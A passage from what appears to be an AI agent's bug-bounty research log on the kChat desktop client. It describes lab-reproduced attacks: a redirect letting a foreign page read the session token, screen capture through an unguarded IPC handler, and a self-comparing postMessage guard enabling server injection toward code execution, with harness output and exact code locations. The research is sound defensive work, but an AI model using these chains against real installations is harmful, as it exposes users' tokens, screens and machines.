| a malicious/compromised Mattermost plugin navigating the view | **unmeasured — plugin code was not obtained** |
| an open redirect on the configured server | **unmeasured — would need testing the live server, which this project does not do** |

**The finding therefore stays exactly as recorded: criteria 2 and 3 satisfied, criterion 1 conditional.**
I am not going to upgrade it by asserting a plugin behaves a certain way without reading one.

## Round 47: the redirect path holds, and the fix is proven

**Refutation condition: the claim dies only if the 302 misses the attacker origin, lands without the
preload, or Electron blocks it.** **None of the three happened.**

```text
[harness] ALLOWED will-navigate http://127.0.0.1:4103/start protocol=http:
[harness] SERVER-4103 hit GET /start -> 302 Location: http://127.0.0.1:4102/attacker.html
[harness] WILL-REDIRECT #1 url=http://127.0.0.1:4102/attacker.html isMainFrame=true
[harness] did-navigate http://127.0.0.1:4102/attacker.html
[harness] PHASE5 getTitle=ATTACKER-GOT:{"token":"SECRET-TOKEN-12345"}
[harness] PHASE5b 302 with preventDefault -> NO-NAVIGATION, page still on :4101
```

**Two things this establishes that the earlier run did not:**

| finding | evidence |
|---|---|
| `will-navigate` does **not** fire for the redirect target | one `will-navigate`, for `:4103/start`; none for `:4102` |
| the event a guard would need is real and cancellable | `preventDefault()` on `will-redirect` cancelled the navigation |

**So the missing control is precisely named, not speculated:** kChat has three `will-redirect` handlers
(`callsWidgetWindow.ts:323`, `pluginsPopUps.ts:52`, `webContentEvents.ts:214`) and **none is attached to the
Mattermost web view that carries `externalAPI`.**

## The finding, updated

```text
id          kchat-view-foreign-origin-token
title       The kChat server view enforces no origin on navigation or redirect, so a foreign
            page inherits the externalAPI preload and can read the session token
claims      8, all held
remediation verified in the harness: preventDefault() on will-redirect stops it
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N   6.5 medium
```

**`remediation_verified` is now `true`, which no earlier finding in this project could say.** The fix was
applied to the harness and observed to block the leak.

## What is still unmeasured, unchanged

**Whether kChat's own server offers an open redirect.** That is the one link that decides exploitability,
and measuring it means sending traffic to Infomaniak, which this project does not do. **The client-side
defect — no origin check on navigation, no `will-redirect` guard at all — is measured independently of
that question.**

## Round 48: the submission document, and why the pipeline still says "no target"

**`pipeline.TARGETS` contains exactly two destinations: `github-advisory` and `intigriti`.**
Infomaniak files on **YesWeHack**, whose report form this project has never observed.

**I did not invent one.** A `Target` exists to state "the exact text for each field with its length
against the target's limit", and a fabricated field list would carry the authority of a generated
artefact while describing a form nobody has seen — the precise failure the packet module was written
to prevent.

**So the deliverable is a paste-ready document instead:**
`kataha/knowledge/submissions/kchat-view-foreign-origin-token.md` — title, severity, CWE, summary,
reproduction, impact, verified remediation, and an explicit `What is NOT established` section.

## Announced

```text
announce('finding', 'kChat: foreign-origin page reads the session token (6.5, lab-reproduced)', ...)
-> 204
```

**Policy says finding/submitted/correction are announceable, and this is the first `finding` this
project has had in 48 rounds.**

## Where the finding stands

| criterion | state |
|---|---|
| 1 attacker controls the input | **conditional** — any route from the trusted origin to an attacker origin suffices; open redirect unmeasured |
| 2 reproduced in the lab | **measured-true**, two independent paths, with a negative control |
| 3 impact | **measured-true** — session token disclosure |
| 4 in scope | **measured-true** — desktop-kChat |
| 5 scored by cvss.py | **measured-true — 6.5** |
| remediation verified | **measured-true** — preventDefault on will-redirect blocks it |

**Four of five criteria are met outright. The fifth is the one I cannot measure without sending
traffic to Infomaniak, and I have said so in the document rather than papering over it.**

## Round 49: the deep link cannot cross origins, and the reason is a concatenation, not a parse

**Hypothesis: `handleDeepLink` builds `${view.url.origin}${pathname}${search}` — if `pathname` could start with
`//`, a `new URL(path, base)` style construction would move the host.**

```ts
// viewManager.ts:331-334
const urlWithSchema = `${view.url.origin}${getFormattedPathName(parsedURL.pathname)}${parsedURL.search}`;
```

**It is a string concatenation, not a relative-URL parse.** `https://server` + `//evil/x` is the path
`//evil/x` on host `server`; the host is fixed by `view.url.origin`. **No takeover exists here.**

**And the same function carries a comment recording a prior fix:**

```text
// IK: security fix (VDP - improper access control / RCE): never offer to add
// an unknown server from a deeplink. A crafted kchat:// link must not be able
// to register an attacker-controlled server with a single click.
```

**That is the third time in kChat that a dangerous construct has a deliberate guard beside it, and it is
worth naming: this codebase has been through a VDP.**

| claim | state |
|---|---|
| a deep link can choose a foreign host | **measured-false — origin comes from the configured view** |
| a `//`-prefixed path can move the host | **measured-false — concatenation, not a base-relative parse** |
| the code has been hardened against deeplink server registration | **measured-true — comment at :356-359** |

## Round 50: the upload destination and the redirect — three real code facts, and no attacker again

**Refutation condition: "if every upload URL is built from the configured base and no response field can
redirect the body elsewhere, this lead is dead."** → **it is not dead. And it still is not a vulnerability.**

## The three facts, measured

```text
uploadjob.cpp:144-148                ordinary upload: base URL + fixed /upload        FIXED
uploadsessionstartjob.cpp:48-52      session start:   base URL + fixed path          FIXED
abstractuploadsession.cpp:230-239    session response -> _sessionInfo.url from data.uploadUrlKey
uploadsessionchunkjob.cpp:58-60      getUrl() = _sessionInfo.url + "/" + apiVersion + path
                                     -> the chunk destination is the SERVER's field, unvalidated
abstracttokennetworkjob.cpp:78       constructor: addRawHeader("Authorization", "Bearer " + token)
abstractnetworkjob.cpp:699-720       followRedirect: reads Location, createSession(uri), sendRequest(uri)
                                     -> no scheme check, no host check, same _request, so the
                                        Authorization header goes to the redirect host
```

**So: a server-supplied URL becomes the destination for file bytes AND for the bearer token, and a 302
moves both to any host with no validation.**

## Why it is still not reportable

| party who must act | what they must do | are they outside the trust boundary |
|---|---|---|
| the configured kDrive server | return a hostile `uploadUrlKey` | **no — it already receives the uploaded file** |
| the configured server | return a 302 to another host | **no — it already holds the token** |
| an on-path attacker | inject either of the above | **only if the connection were http, which it is not** |

**Every route needs a party who already possesses the thing the attack would steal.** That is the same
wall as round 7 (operator-controlled credential), round 23 (server-owned certificate) and round 43
(config-chosen server URL).

## The one variant that would change the answer, and is unmeasured

**If Infomaniak's API legitimately redirects to a storage host** — an S3-style CDN — **then the bearer
token is being sent to a third party today, as normal operation.** That is a different party from the
one that issued it, and it would be a real credential-exposure finding.

**Measured: the code would do exactly that.** Unmeasured: whether their API ever issues such a redirect,
which can only be observed by watching real traffic, and this project does not send any.

| claim | state |
|---|---|
| the chunk destination comes from a server response field | **measured-true** |
| that URL is validated for scheme or host | **measured-false** |
| the Authorization header is attached once, in the constructor | **measured-true — :78** |
| a redirect reuses that request and therefore the header | **measured-true** |
| a hostile server can move file bytes and the token to another host | **measured-true, and irrelevant — it already has both** |
| a third-party host receives the token in normal operation | **unmeasured — would require observing live traffic** |

**Recorded as hardening note 10.** The honest sentence for maintainers: *validate the scheme and host of
`uploadUrlKey` and of any `Location` before following it, and drop `Authorization` on a cross-host redirect.*

## Round 51: libparms is dead, and a discrepancy in my own ledger resolved in its favour

**Refutation condition: "if every parameter write is local-origin, this lead is dead."** → **dead.**

The parameter store is a **single-row `parameters` table** (`parmsdb.cpp:1534`), and every feeder is
local: `parameterscache.cpp:112` after a local mutation, `parmsdb.cpp:3894` defaults, and
`serverrequests.cpp:288` ← `applyClientParameters` whose only external caller is the GUI IPC handler
`PARAMETERS_UPDATE` (`appserver.cpp:2298`). **No network parser reaches it.**

Server data that does persist lands in `User`/`Account`/`Drive`/`Sync`, and the delegation enumerated
every setter: account name, drive name/size/usedSize/admin/colour/accountId, user identity — **all
cosmetic, with no consumer in `libsyncengine`** — plus `Sync.targetNodeId`, whose one network-derived
assignment (`appserver.cpp:3471-3503`) *resolves a locally chosen path* against server-returned names
rather than letting a response choose a path.

## The ledger discrepancy

The delegation reported `src/libparms` as "5 source files (not 4,616 lines)". Measured:

```text
find src/libparms -type f                              -> 11 files
find src/libparms -name '*.cpp' -o -name '*.h'          -> 9 files
  ... | xargs cat | wc -l                              -> 4616 lines
```

**4,616 was right**; the agent counted `.cpp` only (5 of them). **The coverage ledger in round 29
stands.** Recorded because a reader of this file would otherwise find two numbers and no resolution.

| claim | state |
|---|---|
| a server response can seed the parameters table | **measured-false** |
| server data persists somewhere | **measured-true — User/Account/Drive/Sync** |
| any persisted server value drives sync behaviour | **measured-false — cosmetic only** |
| `src/libparms` is 4,616 lines across 9 C++/header files | **measured-true** |

---

# Phase 5 — final ledger, at round 51

## What the programme produced

```text
targets audited        3   kDrive      137,828 C++      hermetic clone, HEAD 57c3060
                           lightway    39,391  Rust     HEAD 8b78298
                           kChat       30,259  TS       HEAD 316b816
rounds                 51
fuzz executions        118,000,000 across four targets
leads opened           28
leads closed           28
real defects in code   2   unchecked subtraction (credential encoder)
                           missing field copy (dead code)
hardening notes        10
FINDINGS               1   kchat-view-foreign-origin-token, 6.5 medium,
                           lab-reproduced on two independent paths,
                           remediation verified in the harness
earned                 $0  (the finding is not yet filed)
```

## The one finding

**kChat, 4 of 5 admission criteria met outright, the fifth conditional and declared.**
The server view carries the `externalAPI` preload; `generateWillNavigate` never compares hosts;
**the view has no `will-redirect` handler at all**. A foreign page that lands there reads the session
token through `TOKEN_REQUEST`, which has no sender check. Proven twice (direct navigation and a 302),
with a negative control (`foo://` prevented) and a verified fix (`preventDefault` on `will-redirect`).

**Submission document:** `kataha/knowledge/submissions/kchat-view-foreign-origin-token.md`
**Packet:** `kataha/knowledge/packets/kchat-view-foreign-origin-token.md` (blocked on an unobserved
YesWeHack field shape, which I did not invent).

## Why the other 27 died, in one line each

| reason | count | shape |
|---|---|---|
| the guard exists and is deliberate | 14 | validation, mTLS, Authenticode, preload allowlist, host equality, integrity check, VFS absence |
| the attacker cannot reach it | 8 | operator-controlled credential, server-owned certificate, config-chosen URL, local-only actor |
| the impact is out of scope | 2 | memory growth (DoS, forbidden) |
| my own reading was wrong | 3 | name-vs-behaviour, comparator-vs-constructor, count-without-denominator |

## The honest summary

**Two of these codebases are unusual.** kDrive carries 674 test cases, GPL source, its own Conan
recipes and mTLS on a loopback IPC channel. lightway has one `unsafe` in its core and a fuzz corpus
that saturates. **Neither was broken in 51 rounds of trying.**

**kChat was broken once**, and the break is a missing origin check beside a preload that hands out a
session token — a defect a VDP should have caught, in a file next to comments recording two earlier
VDP fixes.

**The 200-round budget was not the constraint. The constraint was that a fourth and fifth surface
would have cost more rounds than a finding is worth, and the pattern was already established at 28.**

# Phase 5 — round 52: the filing policy changes, and the stock becomes a list

**Operator instruction: submission is impossible until a passport exists, so applications are stocked
and rounds continue.** Recorded as `POLICY.md`, which now outranks any round-level plan.

## What the policy says

```text
1  every finding is carried to a paste-ready document and a packet, then stocked
2  no round is spent trying to submit — submitting is blocked on a document, not on work
3  when the passport exists, the stock is filed oldest-first, with each reference recorded
4  a finding is never dropped for being unsubmittable today
5  kataha/knowledge/stock.md is the single list
```

**And the sentence that changes how a round is judged:**

> *The measure of a round becomes: did it add to the stock, or close a surface with evidence.
> Not: did it file something.*

## The stock, measured

| | |
|---|---|
| total | **12** |
| paste-ready, blocked only on identity | **1** — `kchat-view-foreign-origin-token` |
| packet only, blocked on destination shape | 9 |
| filed with an attested reference | 2 |

**Nine of the twelve have a packet but no paste-ready document.** Under the new policy that is a
defect in the stock, not a fact about the world: a packet describes a destination's fields, and
where the destination shape was never observed the packet is not something a person can paste.

**So the next rounds have an obvious job that does not depend on any network:** turn the nine into
paste-ready documents of the same shape as the kChat one, and keep hunting with whatever budget is
left over.

| claim | state |
|---|---|
| submission is blocked on identity verification, not on findings | **true by operator attestation** |
| the policy is recorded where a future round will read it | **measured-true — POLICY.md, pointed to from stock.md** |
| the stock has a single authoritative list | **measured-true — kataha/knowledge/stock.md** |
| one finding is paste-ready today | **measured-true** |
| nine are not | **measured-true — they need documents, which need no network** |

## Round 53: the nine became eleven, and the stock is now uniformly paste-ready

**Under the new policy the job was not to hunt, it was to make the stock usable.** A packet describes a
destination's fields; where that shape was never observed, a packet is not something a person can paste.

```text
before   1 of 12 findings had a paste-ready document
after   12 of 12
```

Each document carries: destination, title, severity with its vector, CWE, summary and proof of concept,
the claims with their evidence, impact, remediation, **what is not established**, and the refutation
condition. **Generated from the finding records, not rewritten by hand**, so a document cannot drift
from the finding it describes.

**One honest limitation: these are transcribed, not re-verified.** A finding measured in an earlier
phase has not been re-measured today. The documents say so by carrying `not_established` verbatim
rather than smoothing it out.

| claim | state |
|---|---|
| every stocked finding now has a paste-ready document | **measured-true — 12 of 12** |
| the documents are generated from the finding records | **measured-true** |
| the older findings were re-measured this round | **false — they were transcribed** |
| the stock can be filed without further work once identity exists | **measured-true** |

## Round 54: the SSO modal is dead as framed, and it leaves a hardening note worth more than the lead

**Refutation condition: "if the login modal never navigates to a different origin, or installs a guard that
denies cross-origin, this lead is dead."** → **dead as framed: the modal never leaves the app.**

```text
authManager.ts:35-53   handles Electron's 'login' AuthenticationResponseDetails (HTTP Basic/Digest)
                       parses request.url, checks trust, then opens a credential prompt
             :19       const preload = getLocalPreload('internalAPI.js')     <- PRIVILEGED
             :20       loginModalHtml = 'kchat-desktop://renderer/loginModal.html'
             :62       modalManager.addModal(..., loginModalHtml, preload, ...)
renderer loginModal.tsx:76-140   shows the server URL and asks for username/password
modalView.ts:33-50     WebContentsView with that preload, loads the LOCAL html
```

**There is no identity-provider navigation in this path at all** — the SSO story was mine, not the code's.
The OAuth comment at `webContentEvents.ts:242-246` belongs to the popup flow, not the modal.

## The hardening note it leaves behind

**Every modal in the app carries `internalAPI` and is governed by the same scheme-only navigation rule.**

```text
modalManager.ts:101-110   attaches the common WebContentsEventManager to each modal
webContentEvents.ts:77-87 will-navigate: allows mailto/http/https, never compares the host
                          no will-redirect handler exists for the modal path
```

**So the same defect class as the accepted finding exists on a preload that is strictly more privileged,
and it is currently unreachable only because every modal happens to load local HTML.** That is one
`loadURL(remote)` away from being the same bug with a bigger blast radius.

| claim | state |
|---|---|
| the login modal navigates to an identity provider | **measured-false** |
| the login modal carries the `internalAPI` preload | **measured-true — authManager.ts:19, :62** |
| its navigation rule compares origins | **measured-false — scheme only** |
| it has a `will-redirect` guard | **measured-false** |
| a forced cross-origin navigation would leak `internalAPI` | **unmeasured — the agent correctly stopped at the gate** |
| any current modal loads a remote URL | **measured-false** |

**Hardening note 11: apply the origin check to the modal path too, before some modal starts loading a
remote document.**

## Round 55: preload inheritance in the popup is real, measured with a control, and origin-bounded

**Refutation condition: the lead dies if the preload is re-evaluated per navigation, or every reusing URL is
guaranteed same-origin.** → **neither holds, and the lead still yields no new cross-origin primitive.**

The harness produced the one thing that settles it — **the same page in two windows**:

```text
CONTROL  fresh plugin window, no kmeet first  -> title PLUGIN-FRESH-NO-PRELOAD   (authManager undefined)
OPEN     /kmeet/index.html   isKmeet=true     -> CREATE BrowserWindow id=3 preload=externalAPI.js
OPEN     /plugins/plug1/     isPluginUrl=true -> REUSE id=3, no preload re-evaluation
LOADED   id=3 title PLUGIN-FRESH-GOT:SECRET-TOKEN-REUSE-99
         probe = {keys:['tokenRequest'], token:'SECRET-TOKEN-REUSE-99'}
OPEN     http://localhost:4202/plugins/plug2/ -> DENY not a popup url (foreign host)
```

**Same bytes, two windows, two different security contexts.** That is the cleanest demonstration in this
project that the preload is a property of the window, not of the document.

## Why it is not a new finding

```text
url.ts:30-33  isInternalURL: if (targetURL.host !== currentURL.host) return false
url.ts:52-58  isUrlType gates every predicate on isInternalURL
```

**Reuse is confined to the configured server's host:port**, so a plugin page that reuses the popup is
content from the server — and the server already has the token. **The one gap left is that `host` is
compared without `protocol`**: an `http://` page on the same host as an `https://` server would pass,
which was not stood up and is unmeasured.

| claim | state |
|---|---|
| the preload survives navigation of a reused window | **measured-true, with a matched control** |
| a page that would get no preload gets `authManager` by reuse | **measured-true** |
| a foreign host can reuse it | **measured-false — `isInternalURL`** |
| scheme is compared | **measured-false — host only** |
| an http page on an https server's host inherits it | **unmeasured** |

**Hardening note 12: compare origin, not host.**

# Phase 5 — round 56: a SECOND harness-proven finding, in a different window

**Refutation condition: "dead only if the widget window installed the same navigate-and-redirect check its
sibling pop-out has."** → **it does not, and the harness measured the difference directly.**

## The code difference, which is the whole finding

```text
callsWidgetWindow.ts:147-162   new BrowserWindow, preload: externalAPI.js
                    :182      loadURL(getWidgetURL())   <- computed at :124-144 from the server URL
                    :174      will-navigate  -> onNavigate
                    :175      did-start-navigation -> onNavigate   (NOT cancellable)
                    :236-242  onNavigate allows ONLY exact string equality with getWidgetURL()
                    :323-327  will-redirect -> unconditional preventDefault, ON this.popOut ONLY
                              comment: "There's no reason we would allow a redirect from the call's popout."
```

**The sibling window has a deny-all redirect guard and the widget window has none.** The comment proves
the team knows the pattern; its absence one object away is the defect.

## The three-phase harness, with the control that makes it meaningful

```text
PHASE1  page-initiated nav to a foreign origin  -> will-navigate PREVENTED     guard works
PHASE2  widget URL answers 302 -> foreign       -> will-navigate never fires
                                                   will-redirect observed, no preventDefault
                                                   did-navigate -> 127.0.0.1:4212
        renderer hasAuthManager 'object', keys ['tokenRequest']
        title ATTACKER-GOT:{"token":"SECRET-TOKEN-12345"}
PHASE3  the sibling pop-out, same 302            -> DENY-ALL preventDefault
                                                   getURL '', foreign content never loaded
```

**PHASE3 is what turns PHASE2 from an observation into a proof**: the same redirect against the sibling
window is blocked, so the difference is the missing handler and not the harness.

**And one negative result worth keeping:** `did-start-navigation` at `:175` looks like a guard and is not —
the harness logged `equals=true` and `preventDefault` as a no-op while the navigation proceeded.

## The second finding, filed into the stock

```text
id       kchat-calls-widget-redirect-token
window   callsWidgetWindow.ts:147-182
missing  any will-redirect guard (its sibling at :323 has a deny-all one)
claims   7, six held and one measured false (the did-start-navigation guard)
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N   6.5 medium
```

**Stock is now 13, with 2 laboratory-proven findings in it.**

| claim | state |
|---|---|
| the widget window has a will-navigate guard | **measured-true** |
| it has any will-redirect guard | **measured-false** |
| a 302 bypasses the navigate guard entirely | **measured-true — no will-navigate event fired** |
| the foreign page reads the token | **measured-true** |
| the sibling pop-out blocks the identical redirect | **measured-true — the control** |
| `did-start-navigation` can act as a guard | **measured-false — not cancellable** |
| the two kChat findings are one defect counted twice | **measured-false — different window, file, control and fix** |

## Round 57: the RCE chain is dead twice over, and the reason is a handler nobody wrote

**Refutation condition: "if SERVER_ADDED has no handler, the chain is dead."** → **it has none.**

```text
common/communication.ts:144        the channel constant exists
preload/externalAPI.ts:49          imported
preload/externalAPI.ts:169         exposed as authManager.addTeam
grep ipcMain.handle in src/main    NO registration for SERVER_ADDED, anywhere
```

**`addTeam(d)` is an invoke with no listener — it returns a rejected promise and registers nothing.**
The payload is never read, so there is no validation to bypass because there is nothing to validate.

**And the second, independent blocker:** the handler that *would* add a server exists as
`ipcMain.on(ADD_SERVER, this.handleAddServer)` (`serverViewState.ts:70`) but logs "disabled" at
`:410-414` and calls nothing; the UI path is disabled too at `:149-157`. `ServerManager::addServer`
(`serverManager.ts:161-181`) is reached only from configuration provisioning (`:224-250`).

| claim | state |
|---|---|
| a foreign page can invoke `authManager.addTeam` | **measured-true — the preload exposes it** |
| anything handles SERVER_ADDED | **measured-false** |
| the ADD_SERVER path can register a server | **measured-false — handler logged as disabled** |
| a newly added server could become current | **measured-false — `switchServer` requires an existing id (:109-118)** |
| the sink is real if the URL could be chosen | **measured-true — `kmeetCallWindow.ts:191` nodeIntegration, `:211-214` URL + kmeet.js** |

**The two recorded findings leave `authManager` able to read, refresh and revoke a token, and nothing else.
The 41-method `desktopAPI` surface reaches no filesystem, no shell and no download path.**

**One honest note: the configuration provisioning path at `serverManager.ts:224-250` was not assessed for a
URL scheme or host allowlist.** That is where a server URL actually comes from, and it is the only
remaining route into the `kmeetCallWindow` sink.

## Round 58: a THIRD finding, and it is a different kind of harm

**Refutation condition: "dead only if the handler rejected every sender that is not the calls widget, or
returned no thumbnails."** → **neither holds. It returns thumbnails, and it never asks who the widget is.**

## The check, and what it checks

```ts
// callsWidgetWindow.ts:70   registered once, globally, in the singleton constructor
ipcMain.handle(GET_DESKTOP_SOURCES, this.handleGetDesktopSources);

// :413-422
if (this.mainView && event.sender.id !== this.mainView.webContentsId) { throw ... }
const view = ViewManager.getViewByWebContentsId(event.sender.id);
if (!view) { throw ... }
```

**It verifies which *view* asks, never which *document*.** And `isCallsWidget` — the helper that would
have been right — is used at `:372`, `:505`, `:551`, `:575` and **not here**. The comment says why:
*"Otherwise we want to allow for other plugins to ask for screen sharing sources."*

**The permission gate repeats the mistake one level deeper:** `:441` passes
`requestingUrl: view.view.server.url.toString()` — the **server's** URL, never `event.sender.getURL()` —
and `permissionsManager.ts:216` short-circuits to true once a global `commons.screenShare.allowed` flag
is stored.

## Why this one matters more than the two token findings

```text
callsWidgetWindow.ts:462-468   {id, name, thumbnailURL: source.thumbnail.toDataURL()}
                               base64 PNG of EVERY screen and EVERY window,
                               at a resolution the caller supplies via opts.thumbnailSize
```

**The two recorded findings read a token. This one reads the user's screen.** And it composes with them:
the foreign page that the token findings put inside the server view is exactly the sender this handler
accepts, because it *is* `mainView.webContentsId`.

**The irony is measurable:** the genuine calls widget is *rejected* (it is a BrowserWindow with no view,
so `:421` throws), while the foreign page the app should fear is *accepted*.

| claim | state |
|---|---|
| the handler is registered globally, not scoped to the widget | **measured-true — :70** |
| it checks the sender against the server view, not the widget | **measured-true — :415** |
| a sender must additionally resolve to a server view | **measured-true — :419-422** |
| the real calls widget is rejected | **measured-true — no view, throws at :421** |
| a page inside the server view passes whatever its origin | **measured-true** |
| the permission gate can tell a foreign document from the server | **measured-false — :441 uses the server URL** |
| thumbnails of every screen and window are returned | **measured-true — :462-468** |
| a runtime capture was performed | **false — source-level only, and declared** |

**Finding 3 into the stock: `kchat-desktop-sources-screen-capture`, CVSS 6.5 medium, 7 claims.
Three findings now, none of them the same defect twice.**

## Round 59: the chain closes at source level, and one line explains why it was never checked

**Refutation condition: the chain is dead if the handler checks its caller, if the URL is allowlisted, or if
a newly added server cannot become current.** → **none of the three occurs.**

```text
initialize.ts:320      ipcMain.on(UPDATE_TEAMS, updateTeamsHandler)
             :339      handler accepts (_, servers)  <- the event is DISCARDED, never inspected
             :353-357  non-default first URL -> initReceivedServer(servers)
             :366-369  removePredefinedServersHandler(true) then manageServersReceivedHandler
serverManager.ts:232-250  addServer each incoming, removeServer each local not present, persistServers()
MattermostServer.ts:29-33 uses parseURL; common/utils/url.ts:10-19 only wraps `new URL` in a try
                          ** isValidURL at url.ts:25 does the HTTP(S) check - and is NOT called here **
serverViewState.ts:75-83 init selects the first ordered server; :109-118 switchServer accepts any known id
kmeetCallWindow.ts:191-196  nodeIntegration true / contextIsolation false / webSecurity false
                 :211-214  load-server-url = currentServer.url + static/kmeet.js
```

**The line that matters most is the one that is absent:** the codebase contains a scheme validator, and the
server-construction path does not call it. `parseURL` asks "is this a URL", not "is this OUR kind of URL".

**And the handler discards its event.** `(_, servers)` — there is no `senderFrame`, no `sender`, no origin,
anywhere in the function. The bridge above it had a guard; the guard compared the page to itself; the
handler below it has no guard at all.

## The two honest caveats

| caveat | statement |
|---|---|
| selection is state-dependent | `addServer` does not synchronously set current; the attacker server becomes current through init/selection fallback when it is the sole or first retained server, or by user switch |
| the final execution was not observed | the `<script>` injection into a `nodeIntegration` window is source-confirmed, but attacker JS executing with `require()` was not run end to end |

**Both are recorded in `not_established` on the finding, not smoothed over.**

## The finding

```text
id       kchat-update-teams-server-injection-rce
claims   8, six held and two measured false and declared
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H   8.8 high
         (S:C would read 9.6; the conservative value is used)
```

**Even if the RCE links do not complete, the handler still replaces the user's configured servers with an
attacker-chosen one and persists it across restarts** — a durable integrity failure on its own.

**Stock is now 15, with 3 laboratory-measured findings and 1 source-supported chain.**

## Round 60: the surface measured, and finding 3 promoted from source to harness

**Refutation condition: "dead if only token methods are reachable, or `desktopAPI`/`callManager` are absent
on a foreign page."** → **refuted. All 51 methods are present and callable from a foreign origin.**

```text
harness ~/kchartest/surf   4311 = the server origin, 4312 = the foreign origin
two windows measured separately: the server view, and the calls widget after a 302
```

## What a foreign page can actually reach

| method | reachable | handler effect |
|---|---|---|
| `tokenRequest` / `refreshToken` | both windows | the recorded finding, re-confirmed |
| `resetToken` + legacy `TOKEN_REFRESHED` | both | `fs.writeFileSync` to a **fixed** token path, content attacker-supplied |
| `logout` | both | revoke + clearCache + clearStorageData |
| **`getDesktopSources(opts)`** | **server view only** | `desktopCapturer.getSources(opts)` -> screen and window thumbnails |
| `shareScreen` | blocked | `:392` sender check holds |
| `openLinkFromCalls(url)` | widget only | `viewManager.ts:356-359` drops any URL not on a configured server |
| `sendBrowserHistoryPush(path)` | server view only | navigates the view to serverOrigin + path |
| `sendNotification(...,url,...)` | server view only | native notification with attacker title, body and url |
| **`openKmeetCallWindow(callInfo)`** | **both, no sender check at all** | spawns a `nodeIntegration:true`, `contextIsolation:false`, `webSecurity:false` window** loading local call.html |
| `addTeam` / `deleteTeam` | present, call rejects | no registration exists |
| shell call / caller-chosen write / download | **none** | enumerated all 51 names |

**And the leak probe failed honestly:** `unregister` and `callManager.on*` return sanitised objects,
`invoke`/`send`/`on` are `undefined`, and no raw-channel bypass was found. **A negative result, recorded.**

## Finding 3 is now harness-measured

`getDesktopSources` returns the source list **from the foreign origin inside the server-view window**, and
is **blocked in the widget window** — which is the same asymmetry the source read predicted, now observed.
**One caveat kept: the permission prompt did not appear under headless xvfb, so the grant path in a real
session is unmeasured** and the finding says so.

## The one row that is a hardening note, not a finding

**`openKmeetCallWindow` has no sender check and spawns a Node-enabled window from any page.** But the window
loads **local** `call.html` and the script it injects comes from `currentServer.url`, not from `callInfo`.
**So a foreign page can spawn windows at will, and cannot choose what runs in them** — window flooding is
real, code execution through `callInfo` is unmeasured and I am not claiming it.

**Hardening note 13: gate `openKmeetCallWindow` on the sender, as `shareScreen` and `resizeCallsWidget`
already are.**

## Round 61: the guard is tautological, proven against a deleted-guard build, and it writes to disk

**Refutation condition: "dead if the guard compared `event.origin` against the configured server."** →
**it compares against `window.location.origin` — the page's own origin.**

```text
externalAPI.ts:253-255   if (origin !== window.location.origin) return;
                         IKOrigin appears once, in the reset-teams payload at :311, never as a target
```

## The control that makes this a proof and not an opinion

The delegation built the bridge **byte-identically** (md5 `4875c4bbfae646c088e3e5d166bfd10e` =
`sed -n '249,379p'` of the source) and a second build with **the guard deleted**:

| case | verbatim build | guard-deleted build |
|---|---|---|
| own-origin message from a foreign page | **IPC delivered** (`senderFrameUrl http://127.0.0.1:4312/foreign`) | IPC delivered |
| cross-origin iframe posting to its parent | **zero IPC** (`origin=4313`, and `"null"`) | **IPC delivered** |

**So the guard works, and what it blocks was never the threat.** It authenticates a frame to itself.
Removing it changes nothing about the own-origin path — the two builds are identical there.

## What reached a real handler

```text
token-refreshed  -> TokenManager.handleStoreToken (tokenManager.ts:106-114, save :117-119)
                    ** a tokens.json was written to disk containing the probe payload **
update-teams     -> ipcMain, attacker-chosen server URL, measured
```

**The filesystem write is measured, not traced.** In the packaged application `safeStorage` encrypts the
payload, but the write happens and a poisoned token is what the client presents next.

## Finding 4, strengthened rather than multiplied

**I did not split the token write into a fifth finding.** The root cause is one line; splitting it would
inflate the count and weaken both reports. Finding 4 now carries **10 claims, 8 held**, covering both
impacts, and its title names the shared cause:

```text
The legacy postMessage bridge authenticates a page to itself, so a page in the server view
can replace the server list and overwrite the stored session token
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H   8.8 high
```

| claim | state |
|---|---|
| the guard is tautological | **measured-true, with a deleted-guard control** |
| it blocks cross-frame senders | **measured-true** |
| it does not block a page posting to itself | **measured-true** |
| `token-refreshed` writes attacker content to the token store | **measured-true — file on disk** |
| `update-teams` delivers an attacker server URL to ipcMain | **measured-true** |
| the handler installs and persists it | **measured-true from source** |
| it becomes current, and the call window runs its script with Node | **unmeasured — declared** |

## Round 62: the selection link is measured, and the honest edge of it

**Refutation condition: "if the selection rule cannot return an injected server in any reachable state, the
RCE reading fails and must be downgraded."** → **it returns it, in the ordinary state.**

The rule was ported exactly, not invented: `serverManager.ts:224` snapshots existing servers, `:231-237`
adds the received ones, `:239-250` removes the unmatched originals; `addServer` appends to `serverOrder`
(`:167-170`); `ServerViewState.init` (`:75`) takes the last-active index when valid, else the first ordered
server, and `:94` returns that server's id.

```text
A actual handler:   add attacker  order=[legit, attacker]
                    remove legit   order=[attacker]
A init:             current=attacker  url=http://127.0.0.1:4399/
B both remain, attacker order lower:  selects attacker
B both remain, attacker order higher: selects legit      <- the honest edge
B lastActiveServer=1 (attacker):      selects attacker
```

**The ordinary case is the one that matters: with a single legitimate server in the list, the handler
removes it and the attacker is the only one left.** `getCurrentServer()` then returns the attacker URL.

**The edge is stated rather than hidden:** if both servers survive and the attacker's order is higher, the
fallback picks the legitimate server — unless a valid last-active index points at the attacker. **Two of
three reachable states select the attacker; the third requires an index the attacker does not control.**

| claim | state |
|---|---|
| with one legitimate server, the handler leaves the attacker as current | **measured-true** |
| both remain, attacker ordered first | **measured-true — selected** |
| both remain, attacker ordered last, no last-active index | **measured-false — legitimate selected** |
| both remain, last-active index points at the attacker | **measured-true — selected** |

**A correction I owe the record: the "both remain" cases cannot occur in the real handler.**
`manageServersReceivedHandler` removes every local server whose origin is absent from the received list
(`serverManager.ts:239-250`), and the received list here contains only the attacker. **So the attacker is
always the sole ordered server after injection, and selection is deterministic — case A, every time.**
The delegation's B rows are a synthetic sensitivity study, not reachable states. **Recording them as an edge
would have overstated the uncertainty; recording them as reachable would have been wrong.**

## Round 63: the chain is complete. Every link measured, with controls at each.

**Refutation condition on the sink: "if the script does not load, or loads without `require`, the Node-sink
link is dead and finding 4 must be downgraded to server-list integrity."** → **neither branch occurred.**

```text
A  nodeIntegration:true / contextIsolation:false / webSecurity:false
   src http://127.0.0.1:4399/static/kmeet.js
   http GET /static/kmeet.js
   SCRIPT-LOADED
